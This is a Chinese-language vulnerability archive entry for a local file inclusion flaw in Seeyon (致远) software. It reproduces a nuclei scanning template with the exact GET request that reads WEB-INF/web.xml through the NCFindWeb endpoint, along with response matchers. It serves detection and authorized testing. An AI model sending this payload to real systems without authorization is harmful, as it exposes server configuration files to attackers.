---
title: 'wooyun-2015-148227: Seeyon WooYun - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: 致远
product: Seeyon WooYun
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/seeyon/wooyun-2015-148227.yaml
biupoc_url: https://poc.biu.life/ti/k0l4TIGvexpMP2AwzfQ5S9kj40xc_ybS2JgzGl3NcQzthmdl_3Y-ZKI3ufgTHkw5h_cO-_aX9tVJbmn3zeTWql-holpp1-CbxnrPi95m7BE
references:
- https://github.com/myh0st/scripts/blob/master/poc-yaml-seeyon-wooyun-2015-148227.py
- https://github.com/zhibx/fscan-Intranet/blob/main/pocs/seeyon-wooyun-2015-148227.yml
- https://github.com/P001water/P1soda/blob/master/P1soda%20-%20Poc%E6%96%87%E6%A1%A3.md
- https://github.com/chaitin/xray/issues/1568
- https://blog.csdn.net/xiru9972/article/details/115348571
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.2.3
- https://www.scribd.com/document/750003702/nykaa
---

# wooyun-2015-148227: Seeyon WooYun - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/k0l4TIGvexpMP2AwzfQ5S9kj40xc_ybS2JgzGl3NcQzthmdl_3Y-ZKI3ufgTHkw5h_cO-_aX9tVJbmn3zeTWql-holpp1-CbxnrPi95m7BE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Seeyon WooYun
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Seeyon WooYun allows remote attackers to include the content of locally stored content and disclose it back to the attacker via local file inclusion.

## PoC

```yaml
id: wooyun-2015-148227

info:
  name: Seeyon WooYun - Local File Inclusion
  author: princechaddha
  severity: high
  description: Seeyon WooYun allows remote attackers to include the content of locally stored content and disclose it back to the attacker via local file inclusion.
  reference:
    - https://wooyun.x10sec.org/static/bugs/wooyun-2015-0148227.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22,CWE-73
  metadata:
    max-request: 1
  tags: seeyon,wooyun,lfi,zhiyuan,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/NCFindWeb?service=IPreAlertConfigService&filename=WEB-INF/web.xml"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "<servlet-name>NCInvokerServlet</servlet-name>"
        part: body

      - type: word
        part: header
        words:
          - "application/xml"
# digest: 4b0a0048304602210094c949709b8ac8140faf41c13f5bd751f8008332f1c64df06cd52ff7ef25704a022100a7323a9f602edd7e4c57b9a949897203157b2ff7ede686062e1afc37dcda8642:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wooyun-2015-148227-seeyon-wooyun-local-file-inclusion.yaml`](../../pocs/2025/2025_wooyun-2015-148227-seeyon-wooyun-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/seeyon/wooyun-2015-148227.yaml
- https://github.com/myh0st/scripts/blob/master/poc-yaml-seeyon-wooyun-2015-148227.py
- https://github.com/zhibx/fscan-Intranet/blob/main/pocs/seeyon-wooyun-2015-148227.yml
- https://github.com/P001water/P1soda/blob/master/P1soda%20-%20Poc%E6%96%87%E6%A1%A3.md
- https://github.com/chaitin/xray/issues/1568
- https://blog.csdn.net/xiru9972/article/details/115348571
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.2.3
- https://www.scribd.com/document/750003702/nykaa
